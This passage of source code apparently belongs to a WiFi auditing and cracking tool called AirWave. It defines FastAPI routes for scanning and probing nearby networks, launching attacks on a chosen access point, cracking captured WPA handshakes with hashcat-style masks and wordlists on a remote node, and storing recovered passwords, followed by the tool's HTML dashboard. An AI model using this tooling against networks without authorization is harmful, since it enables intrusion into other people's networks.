@app.post("/api/library/import")
async def library_import(file: UploadFile = File(...)):
    try:
        data = json.loads((await file.read()).decode("utf-8"))
    except Exception as e:
        return {"ok": False, "error": f"JSON 解析失败: {e}"}
    if not isinstance(data, dict) or not isinstance(data.get("aps"), dict):
        return {"ok": False, "error": "格式不对：需要包含 aps 字段"}
    merge_library(data)
    return {"ok": True, "aps": len(load_library()["aps"])}


@app.get("/api/time")
async def system_time():
    return {"ok": True, "timezone": APP_TIMEZONE,
            "now": time.strftime("%Y-%m-%d %H:%M:%S"),
            "utc_offset": time.strftime("%z"), "epoch": int(time.time())}


@app.get("/api/ssids/public")
async def public_ssid_list(count: int = 200):
    """返回随包携带的公开 WiFi 数据集 SSID（WiGLE / Kaggle 授权数据）。"""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "public_ssids.json")
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception as e:
        raise HTTPException(500, f"公开 SSID 数据集读取失败: {e}")
    items = data.get("items") or []
    count = max(1, min(2000, int(count or 500)))
    picked = items[:count]
    return {"ok": True, "count": len(picked), "total": len(items),
            "source": data.get("source", ""), "area": data.get("area", ""),
            "collected": data.get("collected", ""),
            "items": picked}


@app.get("/api/scan/status")
async def scan_status():
    with state_lock:
        out = dict(scan_state)
        snapshot = gps_service.build_location_snapshot()
        effective_location, effective_source, effective_reason = gps_service.effective_scan_location()
        out["location"] = dict(effective_location)
        out["location_sources"] = snapshot["sources"]
        out["location_selection"] = {
            "active_source": effective_source,
            "selection_reason": effective_reason,
            "selection_mode": snapshot["selection_mode"],
            "fallback_sec": snapshot["fallback_sec"],
            "stale_warn_sec": snapshot["stale_warn_sec"],
            "priority_order": snapshot["priority_order"],
        }
        return out


@app.get("/api/regdomain")
async def regdomain_status():
    country = get_regdomain()
    return {"ok": True, "country": country, "supported": list(REG_COUNTRIES),
            "bands": regdomain_band_hint(country)}


@app.get("/api/radar/status")
async def radar_status():
    return get_radar_status()


@app.post("/api/regdomain")
async def regdomain_set(req: RegdomainModel):
    country = (req.country or "").strip().upper()
    if country not in REG_COUNTRIES:
        raise HTTPException(400, "只支持 US / CN")
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            raise HTTPException(409, "扫描进行中，先停止扫描再切换 regulatory")
    result = set_regdomain(country)
    return result


@app.get("/api/scans")
async def list_scans():
    """列出历史扫描记录；未完成的 live 快照也列出来，避免中断后丢数据。"""
    scans = []
    with state_lock:
        active_scan_id = scan_state.get("scan_id")
        active_status = scan_state.get("status")
    for f in sorted(SCANS_DIR.glob("scan_*.json"), key=lambda x: x.stat().st_mtime, reverse=True):
        entry = {
            "filename": f.name,
            "scan_id": f.name.replace("scan_", "").replace(".live.json", "").replace(".json", ""),
            "status": "error",
            "live": f.name.endswith(".live.json"),
            "timestamp": "", "started_at": "", "ended_at": "", "last_saved_at": "",
            "duration": 0, "ap_count": 0, "station_count": 0,
            "size_kb": round(f.stat().st_size / 1024, 1),
            "error": "",
        }
        try:
            if f.stat().st_size == 0:
                raise ValueError("空文件（写入中断）")
            with open(f, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            is_live = entry["live"]
            if is_live and f.with_name(f.name.replace(".live.json", ".json")).exists():
                continue  # 最终文件已写成，live 是残留，不要重复列一条
            status = str(data.get("status") or ("finished" if not is_live else "interrupted"))
            if is_live:
                status = "running" if (data.get("scan_id") == active_scan_id and active_status == "scanning") else "interrupted"
            entry.update({
                "scan_id": data.get("scan_id") or entry["scan_id"],
                "status": status,
                "timestamp": data.get("timestamp", ""),
                "started_at": data.get("started_at", ""),
                "ended_at": data.get("ended_at", ""),
                "last_saved_at": data.get("last_saved_at", ""),
                "duration": data.get("duration", 0),
                "ap_count": data.get("ap_count", 0),
                "station_count": data.get("station_count", 0),
            })
            # 旧快照没有 station_count 字段时，用关联客户端数 + 未关联设备数兜底
            if not entry["station_count"]:
                _ap_list = data.get("aps", []) or []
                _client_total = 0
                for _ap in _ap_list:
                    _cl = _ap.get("clients") or []
                    _client_total += len(_cl) if isinstance(_cl, list) else int(_ap.get("client_count") or 0)
                entry["station_count"] = _client_total + len(data.get("unassociated", []) or [])
        except Exception as e:
            entry["error"] = f"JSON 解析失败: {str(e)[:80]}"
        scans.append(entry)
    return {"scans": scans}


@app.get("/api/scans/{filename}")
async def load_scan(filename: str):
    """加载历史扫描结果到当前状态"""
    global scan_state
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if not fpath.exists():
        return {"ok": False, "error": "扫描记录不存在"}
    try:
        with open(fpath, "r", encoding="utf-8") as f:
            data = json.load(f)
        known_set = {k.get("bssid", "").lower() for k in load_known()}
        for _ap in data.get("aps", []):
            _ap["tier"] = classify_ap_tier(_ap, known_set)
            _ap["tier_label"] = AP_TIER_LABELS[_ap["tier"]]
        with state_lock:
            scan_state = {
                "status": "done",
                "aps": data.get("aps", []),
                "unassociated": data.get("unassociated", []),
                "started_at": None,
                "duration": data.get("duration", 0),
                "source": "loaded",
                "loaded_timestamp": data.get("timestamp", ""),
                "scan_file": safe_name,
                "scan_id": data.get("scan_id", ""),
                "ended_at": data.get("ended_at", ""),
                "last_autosave_at": data.get("last_saved_at", ""),
                "refresh_interval": max(1, int(load_config().get("scan_refresh", 2))),
            }
        return {"ok": True, "ap_count": len(data.get("aps", [])),
                "unassociated_count": len(data.get("unassociated", []))}
    except Exception as e:
        return {"ok": False, "error": str(e)}


@app.delete("/api/scans/{filename}")
async def delete_scan(filename: str):
    """删除历史扫描记录"""
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
    return {"ok": True}


@app.post("/api/attack/start")
async def start_attack(attack: AttackModel):
    params = attack.dict()
    t = threading.Thread(target=run_attack, args=(attack.bssid, attack.channel, attack.essid, params), daemon=True)
    t.start()
    return {"ok": True}


class AssetAttackModel(BaseModel):
    filename: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.post("/api/attack/from_asset")
async def attack_from_asset(req: AssetAttackModel):
    params = req.dict()
    t = threading.Thread(target=run_attack_from_asset, args=(req.filename, params), daemon=True)
    t.start()
    return {"ok": True}


# ---- 字典 ----
@app.get("/api/wordlists")
async def get_wordlists():
    cfg = load_config()
    if not resolve_endpoint(cfg)[0] or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点", "files": []}
    try:
        files = list_wordlists(cfg)
        return {"ok": True, "dir": _wordlist_dir(cfg), "files": files}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200], "files": []}


class WordlistFilterModel(BaseModel):
    name: str
    length: int = 8
    charset: str = "lower_digit"


@app.post("/api/wordlists/filter")
async def filter_wordlist_api(req: WordlistFilterModel):
    cfg = load_config()
    if not resolve_endpoint(cfg)[0] or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点"}
    try:
        return filter_wordlist(cfg, req.name, req.length, req.charset)
    except subprocess.TimeoutExpired:
        return {"ok": False, "error": "过滤超时（字典可能过大）"}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200]}


@app.get("/api/attack/status")
async def attack_status():
    with state_lock:
        return dict(attack_state)


@app.get("/api/known")
async def get_known():
    return load_known()


@app.delete("/api/known/{bssid}")
async def delete_known(bssid: str):
    known = load_known()
    known = [k for k in known if k["bssid"].lower() != bssid.lower()]
    save_known(known)
    return {"ok": True}


# ---- 资产管理 ----
@app.get("/api/assets")
async def list_assets():
    files = []
    lib = load_library()
    ap_lib = lib.get("aps", {}) if isinstance(lib, dict) else {}
    for f in sorted(ASSETS_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if f.is_file() and f.suffix in (".cap", ".hc22000", ".pcap"):
            st = f.stat()
            ftype = "哈希文件" if f.suffix == ".hc22000" else "抓包文件"
            meta = {}
            m = re.search(r"([0-9a-fA-F]{2}(?:[:-][0-9a-fA-F]{2}){5}|[0-9a-fA-F]{12})", f.name)
            if m:
                raw = m.group(1)
                bssid = raw.replace("-", ":") if (":" in raw or "-" in raw) else ":".join(raw[i:i + 2] for i in range(0, 12, 2))
                rec = ap_lib.get(bssid.lower(), {})
                for k in ("protocol", "pmf", "essid", "channel"):
                    if rec.get(k):
                        meta[k] = rec[k]
            files.append({
                "name": f.name,
                "size": st.st_size,
                "size_human": f"{st.st_size/1024:.1f} KB" if st.st_size < 1024*1024 else f"{st.st_size/1024/1024:.2f} MB",
                "type": ftype,
                "modified": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(st.st_mtime)),
                **meta,
            })
    return files


@app.get("/api/assets/{filename}")
async def download_asset(filename: str):
    # 防止路径遍历
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if not fpath.exists():
        return {"error": "文件不存在"}
    return FileResponse(str(fpath), filename=safe_name)


@app.delete("/api/assets/{filename}")
async def delete_asset(filename: str):
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
        return {"ok": True}
    return {"ok": False, "error": "文件不存在"}


# ============================================================
# 前端页面
# ============================================================
HTML_PAGE = r"""
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>AirWave v0.7.2</title>
<style>
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Regular.woff2') format('woff2');
  font-weight: 400;
  font-style: normal;
  font-display: swap;
}
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Medium.woff2') format('woff2');
  font-weight: 500;
  font-style: normal;
  font-display: swap;
}
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Bold.woff2') format('woff2');
  font-weight: 700;
  font-style: normal;
  font-display: swap;
}
:root {
  --bg: #0d1117;
  --bg2: #161b22;
  --bg3: #1c2128;
  --border: #30363d;
  --text: #e6edf3;
  --text2: #8b949e;
  --accent: #58a6ff;
  --accent2: #1f6feb;
  --green: #3fb950;
  --red: #f85149;
  --yellow: #d29922;
  --purple: #bc8cff;
  --font-latin: 'JetBrains Mono', 'Cascadia Code', 'Cascadia Mono', 'Fira Code', 'SFMono-Regular', Consolas, 'Liberation Mono';
  --font-code: var(--font-latin), monospace;
  --font-ui: var(--font-latin), -apple-system, BlinkMacSystemFont, 'Segoe UI', 'PingFang SC', 'Microsoft YaHei', sans-serif;
}
* { margin:0; padding:0; box-sizing:border-box; }
body {
  font-family: var(--font-ui);
  font-variant-ligatures: none;
  font-feature-settings: "liga" 0, "calt" 0;
  background: var(--bg);
  color: var(--text);
  min-height: 100vh;
}
.header {
  background: var(--bg2);
  border-bottom: 1px solid var(--border);
  padding: 16px 24px;
  display: flex;
  align-items: center;
  justify-content: space-between;
}
.header h1 {
  font-size: 20px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 10px;
}
.header h1 .dot {
  width: 10px; height: 10px;
  background: var(--green);
  border-radius: 50%;
  box-shadow: 0 0 8px var(--green);
}
.tabs {
  display: flex;
  gap: 4px;
}
.tab {
  padding: 8px 16px;
  border-radius: 6px;
  cursor: pointer;
  font-size: 14px;
  color: var(--text2);
  transition: all 0.15s;
  border: none;
  background: transparent;
}
.tab:hover { background: var(--bg3); color: var(--text); }
.tab.active { background: var(--accent2); color: #fff; }
.container { max-width: 1200px; margin: 0 auto; padding: 24px; }
.panel { display: none; }
.panel.active { display: block; }
.card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  margin-bottom: 16px;
}
.card-title {
  font-size: 16px;
  font-weight: 600;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 8px;
}
.btn {
  padding: 10px 20px;
  border-radius: 8px;
  border: none;
  cursor: pointer;
  font-size: 14px;
  font-weight: 500;
  transition: all 0.15s;
  display: inline-flex;
  align-items: center;
  gap: 8px;
}
.btn-primary { background: var(--accent2); color: #fff; }
.btn-primary:hover { background: #388bfd; }
.btn-primary:disabled { background: var(--bg3); color: var(--text2); cursor: not-allowed; }
.btn-danger { background: var(--red); color: #fff; }
.btn-danger:hover { background: #ff7b72; }
.btn-ghost { background: var(--bg3); color: var(--text); border: 1px solid var(--border); }
.btn-ghost:hover { background: var(--border); }
.btn-sm { padding: 6px 12px; font-size: 12px; }
table {
  width: 100%;
  border-collapse: collapse;
  font-size: 13px;
}
th {
  text-align: left;
  padding: 10px 12px;
  color: var(--text2);
  font-weight: 500;
  border-bottom: 1px solid var(--border);
  font-size: 12px;
  text-transform: uppercase;
  letter-spacing: 0.5px;
}
td {
  padding: 10px 12px;
  border-bottom: 1px solid var(--border);
}
tr:hover { background: var(--bg3); }
.signal-bar {
  display: inline-flex;
  align-items: flex-end;
  gap: 2px;
  height: 16px;
}
.signal-bar span {
  width: 3px;
  background: var(--border);
  border-radius: 1px;
}
.signal-bar span.active { background: var(--green); }
.badge {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 500;
}
.badge-green { background: rgba(63,185,80,0.15); color: var(--green); }
.badge-red { background: rgba(248,81,73,0.15); color: var(--red); }
.badge-yellow { background: rgba(210,153,34,0.15); color: var(--yellow); }
.badge-blue { background: rgba(88,166,255,0.15); color: var(--accent); }
.badge-purple { background: rgba(188,140,255,0.15); color: var(--purple); }
.status-box {
  padding: 12px 16px;
  border-radius: 8px;
  font-size: 14px;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 10px;
}
.status-idle { background: var(--bg3); color: var(--text2); }
.status-running { background: rgba(88,166,255,0.1); color: var(--accent); border: 1px solid rgba(88,166,255,0.3); }
.status-success { background: rgba(63,185,80,0.1); color: var(--green); border: 1px solid rgba(63,185,80,0.3); }
.status-failed { background: rgba(248,81,73,0.1); color: var(--red); border: 1px solid rgba(248,81,73,0.3); }
.spinner {
  width: 16px; height: 16px;
  border: 2px solid var(--border);
  border-top-color: var(--accent);
  border-radius: 50%;
  animation: spin 0.8s linear infinite;
}
@keyframes spin { to { transform: rotate(360deg); } }
.log-box {
  background: #000;
  border: 1px solid var(--border);
  border-radius: 8px;
  padding: 16px;
  font-family: var(--font-code);
  font-size: 12px;
  line-height: 1.6;
  max-height: 400px;
  overflow-y: auto;
  color: #c9d1d9;
}
.log-box .log-time { color: var(--text2); }
.result-card {
  background: linear-gradient(135deg, rgba(63,185,80,0.1), rgba(63,185,80,0.05));
  border: 1px solid rgba(63,185,80,0.3);
  border-radius: 12px;
  padding: 24px;
  text-align: center;
}
.result-card .ssid { font-size: 18px; font-weight: 600; margin-bottom: 8px; }
.result-card .password {
  font-size: 36px;
  font-weight: 700;
  color: var(--green);
  font-family: var(--font-code);
  letter-spacing: 4px;
  margin: 16px 0;
}
.result-card .meta { color: var(--text2); font-size: 13px; }
.form-grid {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 16px;
}
.form-group { display: flex; flex-direction: column; gap: 6px; }
.form-group label {
  font-size: 12px;
  color: var(--text2);
  font-weight: 500;
}
.form-group input, .form-group select {
  padding: 10px 12px;
  background: var(--bg);
  border: 1px solid var(--border);
  border-radius: 8px;
  color: var(--text);
  font-size: 14px;
  outline: none;
  transition: border-color 0.15s;
}
.form-group input:focus { border-color: var(--accent); }
.form-group.full { grid-column: 1 / -1; }
.known-grid {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(280px, 1fr));
  gap: 16px;
}
.known-card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  position: relative;
}
.known-card .k-ssid { font-size: 16px; font-weight: 600; margin-bottom: 4px; }
.known-card .k-bssid { font-size: 11px; color: var(--text2); font-family: var(--font-code); margin-bottom: 12px; }
.known-card .k-password {
  font-size: 22px;
  font-weight: 700;
  color: var(--green);
  font-family: var(--font-code);
  letter-spacing: 2px;
}
.known-card .k-meta { font-size: 11px; color: var(--text2); margin-top: 8px; }
.known-card .k-del {
  position: absolute;
  top: 12px; right: 12px;
  background: none;
  border: none;
  color: var(--text2);
  cursor: pointer;
  font-size: 16px;
  padding: 4px;
}
.known-card .k-del:hover { color: var(--red); }
.link-btn {
  background: none;
  border: none;
  color: var(--accent);
  cursor: pointer;
  padding: 0;
  font-family: var(--font-code);
  font-size: 11px;
  text-decoration: underline;
  text-underline-offset: 2px;
}
.link-btn:hover { color: #79c0ff; }
.modal-overlay {
  position: fixed;
  inset: 0;
  background: rgba(0, 0, 0, 0.68);
  display: none;
  align-items: center;
  justify-content: center;
  z-index: 9999;
  padding: 16px;
}
.modal-overlay.open { display: flex; }
.modal-card {
  width: 100%;
  max-width: 920px;
  max-height: 90vh;
  overflow-y: auto;
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 14px;
  padding: 18px;
  box-shadow: 0 18px 60px rgba(0, 0, 0, 0.55);
}
.modal-head {
  display: flex;
  align-items: flex-start;
  gap: 10px;
  flex-wrap: wrap;
  margin-bottom: 14px;
}
.modal-head .modal-title { font-size: 16px; font-weight: 600; }
.modal-close {
  margin-left: auto;
  background: var(--bg3);
  border: 1px solid var(--border);
  color: var(--text2);
  border-radius: 8px;
  width: 34px;
  height: 34px;
  cursor: pointer;
  font-size: 18px;
  line-height: 1;
}
.detail-section {
  border-top: 1px solid var(--border);
  padding-top: 14px;
  margin-top: 14px;
}
.detail-section h4 {
  font-size: 13px;
  font-weight: 600;
  margin-bottom: 8px;
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
}
.detail-note {
  font-size: 11px;
  line-height: 1.7;
  color: var(--text3);
  background: var(--bg3);
  border-left: 3px solid var(--border);
  padding: 8px 10px;
  border-radius: 0 6px 6px 0;
  margin-bottom: 8px;
}
.detail-note.warn {
  color: #fbbf24;
  border-left-color: #f59e0b;
  background: rgba(245, 158, 11, 0.08);
}
.lab-tip {
  position: relative;
  display: inline-block;
  cursor: help;
  border-bottom: 1px dotted var(--text3);
}
.lab-tip::after {
  content: attr(data-tip);
  position: absolute;
  left: 0;
  top: calc(100% + 6px);
  width: max-content;
  max-width: 280px;
  padding: 8px 10px;
  border: 1px solid var(--border);
  border-radius: 8px;
  background: #1c2333;
  color: var(--text);
  font-size: 11px;
  font-weight: 400;
  line-height: 1.6;
  white-space: normal;
  box-shadow: 0 8px 24px rgba(0,0,0,.45);
  opacity: 0;
  visibility: hidden;
  transform: translateY(-3px);
  transition: opacity .12s, transform .12s, visibility .12s;
  pointer-events: none;
  z-index: 80;
}
.lab-tip:hover::after {
  opacity: 1;
  visibility: visible;
  transform: translateY(0);
}
.flood-preset {
  border: 1px solid var(--border);
  background: var(--bg2);
  color: var(--text2);
  border-radius: 7px;
  padding: 6px 10px;
  font-size: 12px;
  cursor: pointer;
  transition: border-color .15s, color .15s, background .15s;
}
.flood-preset:hover {
  border-color: #22d3ee;
  color: var(--text);
}
.flood-preset.active {
  border-color: #22d3ee;
  color: #22d3ee;
  background: rgba(34, 211, 238, .08);
}
.cond-tag {
  display: inline-block;
  padding: 2px 6px;
  border-radius: 5px;
  border: 1px solid var(--border);
  background: var(--bg2);
  color: var(--text2);
  font-size: 10px;
  line-height: 1.5;
  margin: 2px 4px 0 0;
  white-space: nowrap;
}
.cond-tag.ok { color: #4ade80; border-color: rgba(74, 222, 128, .35); background: rgba(74, 222, 128, .08); }
.cond-tag.opt { color: #fbbf24; border-color: rgba(251, 191, 36, .35); background: rgba(251, 191, 36, .08); }
.cond-tag.req { color: #f87171; border-color: rgba(248, 113, 113, .35); background: rgba(248, 113, 113, .08); }
.cond-tag.info { color: #22d3ee; border-color: rgba(34, 211, 238, .35); background: rgba(34, 211, 238, .08); }
.cond-tag.warn { color: #fb923c; border-color: rgba(251, 146, 60, .35); background: rgba(251, 146, 60, .08); }
.cond-tag.bad { color: #ef4444; border-color: rgba(239, 68, 68, .35); background: rgba(239, 68, 68, .08); }
.detail-note.ok {
  color: #4ade80;
  border-left-color: #22c55e;
  background: rgba(34, 197, 94, 0.08);
}
.detail-kv {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
  gap: 8px 14px;
  font-size: 12px;
  color: var(--text2);
}
.detail-kv b { color: var(--text); font-weight: 500; }
.empty-state {
  text-align: center;
  padding: 48px 24px;
  color: var(--text2);
}
.empty-state .icon { font-size: 48px; margin-bottom: 16px; opacity: 0.5; }
.progress-bar {
  width: 100%;
  height: 4px;
  background: var(--bg3);
  border-radius: 2px;
  overflow: hidden;
  margin-top: 8px;
}
.progress-bar .fill {
  height: 100%;
  background: var(--accent);
  border-radius: 2px;
  transition: width 0.3s;
}
.footer {
  text-align: center;
  padding: 24px;
  color: var(--text2);
  font-size: 12px;
}

/* ============================================================
   PocketTerm35 适配：3.5" 640×480 触屏 + 物理键盘
   - 触控目标 ≥ 36px，按下有反馈
   - 小屏压缩边距/字号，表格可横向滑动
   ============================================================ */
button, .tab, .btn, .btn-sm { touch-action: manipulation; -webkit-user-select: none; user-select: none; }
.btn:active, .btn-sm:active, .tab:active {
  transform: translateY(1px);
  filter: brightness(0.88);
}
@media (hover: none) {
  .tab:hover { background: transparent; color: var(--text2); }
  .tab.active:hover { background: var(--accent2); color: #fff; }
  .btn-primary:hover { background: var(--accent2); }
  .btn-danger:hover { background: var(--red); }
  .btn-ghost:hover { background: var(--bg3); }
  tr:hover { background: transparent; }
}
@media (max-width: 760px) {
  .header { padding: 7px 10px; gap: 6px; flex-wrap: wrap; }
  .header h1 { font-size: 15px; gap: 6px; white-space: nowrap; }
  .header h1 .dot { width: 8px; height: 8px; }
  .tabs { flex: 1 1 auto; justify-content: flex-end; flex-wrap: wrap; gap: 3px; }
  .tab {
    padding: 7px 9px;
    font-size: 12px;
    min-height: 36px;
    border-radius: 6px;
  }
  .container { padding: 8px; max-width: 100%; }
  .card { padding: 10px; border-radius: 10px; margin-bottom: 10px; overflow-x: auto; }
  .card-title { font-size: 14px; margin-bottom: 10px; gap: 6px; }
  table { font-size: 11.5px; }
  th {
    padding: 6px 6px;
    font-size: 10.5px;
    letter-spacing: 0;
    white-space: nowrap;
  }
  td { padding: 6px 6px; white-space: nowrap; }
  td:nth-child(2) { white-space: normal; overflow-wrap: anywhere; max-width: 130px; }
  td .btn-sm, .btn-sm { padding: 7px 10px; min-height: 34px; font-size: 12px; }
  .btn { padding: 9px 13px; min-height: 40px; font-size: 13px; }
  .status-box { padding: 8px 10px; font-size: 12px; margin-bottom: 10px; gap: 8px; }
  .form-grid { grid-template-columns: 1fr; gap: 10px; }
  .form-group label { font-size: 11px; }
  .form-group input, .form-group select {
    padding: 8px 10px;
    font-size: 16px; /* 避免触屏聚焦时缩放 */
  }
  .log-box { padding: 10px; font-size: 11px; max-height: 240px; }
  .result-card { padding: 14px; }
  .result-card .ssid { font-size: 15px; }
  .result-card .password { font-size: 24px; letter-spacing: 2px; margin: 10px 0; }
  .result-card .meta { font-size: 11.5px; }
  .known-grid { grid-template-columns: 1fr; gap: 10px; }
  .known-card { padding: 12px; }
  .known-card .k-ssid { font-size: 14px; }
  .known-card .k-password { font-size: 18px; }
  .known-card .k-del { top: 8px; right: 8px; font-size: 18px; padding: 6px 8px; }
  .empty-state { padding: 24px 12px; }
  .empty-state .icon { font-size: 32px; margin-bottom: 8px; }
  .footer { padding: 12px; font-size: 11px; }
  .badge { font-size: 10px; padding: 2px 6px; }
}
@media (max-height: 520px) {
  .header { padding: 5px 8px; }
  .tab { min-height: 32px; padding: 5px 9px; }
  .container { padding: 6px; }
  .card { padding: 8px; margin-bottom: 8px; }
  .empty-state { padding: 16px 12px; }
}
</style>
</head>
<body>

<div class="header">
  <h1><span class="dot"></span> AirWave <span style="font-size:12px; font-weight:400; color:var(--text2); font-family:var(--font-code);">v0.7.2</span></h1>
  <div class="tabs">
    <button class="tab active" onclick="switchTab('scan')">扫描</button>
    <button class="tab" onclick="switchTab('gps')">定位</button>
    <button class="tab" onclick="switchTab('assets')">资产</button>
    <button class="tab" onclick="switchTab('attack')">攻击</button>
    <button class="tab" onclick="switchTab('lab')">实验室</button>
    <button class="tab" onclick="switchTab('known')">已知 WiFi</button>
    <button class="tab" onclick="switchTab('library')">资源库</button>
    <button class="tab" onclick="switchTab('config')">配置</button>
    <button class="tab" onclick="switchTab('about')">About</button>
  </div>
</div>

<div class="container">

  <!-- 扫描面板 -->
  <div id="panel-scan" class="panel active">
    <div class="card">
      <div class="card-title">
        <span>周围 WiFi 扫描</span>
      </div>
      <div id="scan-status" class="status-box status-idle">
        <span>就绪，点击下方按钮开始扫描</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button id="scan-btn" class="btn btn-primary" onclick="toggleScan()">扫描一次（45 秒）</button>
        <button id="scan-cont-btn" class="btn btn-ghost" onclick="continueScan()">继续扫描（不停）</button>
        <button id="reg-btn" class="btn btn-ghost" onclick="toggleRegdomain()" title="切换 regulatory US / CN" style="font-family:var(--font-code);font-size:12px;">REG --</button>
        <span id="reg-label" class="badge" style="background:rgba(168,85,247,0.15);color:#c084fc;font-family:var(--font-code);font-size:11px;letter-spacing:0.04em;font-weight:600;" title="当前 regulatory">当前频域：--</span>
        <span id="radar-label" class="badge" style="background:rgba(245,158,11,0.15);color:#fbbf24;font-family:var(--font-code);font-size:11px;letter-spacing:0.04em;font-weight:600;" title="radar detection 状态">RADAR: 读取中…</span>
        <button class="btn btn-ghost" onclick="toggleScanHistory()" style="font-size:13px;">📂 历史扫描 (<span id="history-count">0</span>)</button>
        <span id="scan-band" class="badge" style="background:rgba(59,130,246,0.16);color:#60a5fa;font-family:var(--font-code);font-size:11px;letter-spacing:0.04em;">SCAN IDLE</span>
        <span style="color:var(--text2); font-size:13px;" id="scan-info"></span>
      </div>
      <div style="display:flex; gap:8px; align-items:center; flex-wrap:wrap; margin-top:10px;">
        <label style="display:flex;align-items:center;gap:7px;font-size:13px;color:var(--text2);cursor:pointer;user-select:none;">
          <input id="probe-toggle" type="checkbox" onchange="toggleProbeSwitch()" style="width:16px;height:16px;accent-color:var(--accent);cursor:pointer;">
          Probe 开关
        </label>
        <span style="font-size:12px;color:var(--text3);">开 = 立即执行一次，完成后自动关闭</span>
      </div>
      <div style="display:flex; gap:8px; align-items:center; flex-wrap:wrap; margin-top:8px;">
        <input id="probe-ssid" type="text" placeholder="定向 SSID（可选，多个用逗号分隔；留空=广播 Probe）"
               style="flex:1;min-width:260px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;outline:none;">
        <button id="probe-btn" class="btn btn-ghost" onclick="startActiveProbe()" style="font-size:13px;">主动 Probe</button>
        <span id="probe-info" style="font-size:12px;color:var(--text2);"></span>
      </div>
      <div class="detail-note" style="margin-top:10px;line-height:1.7;">
        主动 Probe 会向每个允许主动发射的信道发送 Probe Request，并读取 AP 的 Probe Response。
        <b>DFS 52–144</b> 在 regulatory 允许时也会发射；可能触发雷达检测或受当地监管限制。
        <b>no IR / disabled</b> 信道不会发射，仍由普通被动扫描覆盖。
      </div>
      <div id="scan-history" style="display:none; margin-top:16px; padding-top:16px; border-top:1px solid var(--border);">
        <div style="font-size:13px; color:var(--text2); margin-bottom:10px; font-weight:500;">历史扫描记录（点击加载，无需重新扫描）</div>
        <div id="history-list" style="display:flex; flex-direction:column; gap:8px;"></div>
      </div>
    </div>
    <div class="card" id="probe-card" style="display:none;">
      <div class="card-title">
        <span>主动 Probe 结果</span>
        <span id="probe-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 个响应</span>
      </div>
      <div id="probe-status" class="status-box status-idle"><span>准备中...</span></div>
      <div id="probe-summary" style="font-size:12px;color:var(--text2);line-height:1.8;margin-bottom:10px;"></div>
      <div id="probe-results"></div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>AP 列表</span>
        <span id="ap-count-label" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 个</span>
      </div>
      <div id="ap-filter-bar" style="display:flex;gap:6px;flex-wrap:wrap;margin:0 0 10px;"></div>
      <details class="detail-note" style="margin:0 0 10px;">
        <summary style="cursor:pointer;font-weight:500;">信号刷新与寻源方法</summary>
        <div style="margin-top:7px;line-height:1.75;">
          后端每 <b id="ap-refresh-sec">2</b> 秒采样一次，页面每 1 秒刷新；表里的 dBm 是当前采样值，不是实时峰值。
          <br><b>找发射源：</b>先按“信号”从强到弱排序，走近最强的那台；每走 1–2 米停 3–5 秒，看当前 dBm 是否持续上升；原地转 360°，用身体挡住设备，信号最弱的方向通常背对 AP，最强方向朝向 AP；换 2–3 个点做交叉，别信单次峰值，反射会让热点虚高。5G 衰减快、方向性更强，适合近距寻源；2.4G 反射多，容易误判。
        </div>
      </details>
      <div id="ap-list">
        <div class="empty-state">
          <div class="icon">📡</div>
          <div>暂无数据，点击「开始扫描」</div>
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>未关联 / 探测中的设备</span>
        <span id="unassoc-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        这些设备当前<b>没有关联任何 AP</b>，只发 Probe Request 在寻找 WiFi。下面的 SSID 是它们在找的网络，<b>不是当前连接</b>。
      </div>
      <div id="unassoc-list">
        <div class="empty-state" style="padding:24px;">
          <div>本次扫描还没有捕获到未关联设备</div>
        </div>
      </div>
    </div>
  </div>

  <!-- GPS / 定位面板 -->
  <div id="panel-gps" class="panel">
    <div class="card">
      <div class="card-title">
        <span>定位链路</span>
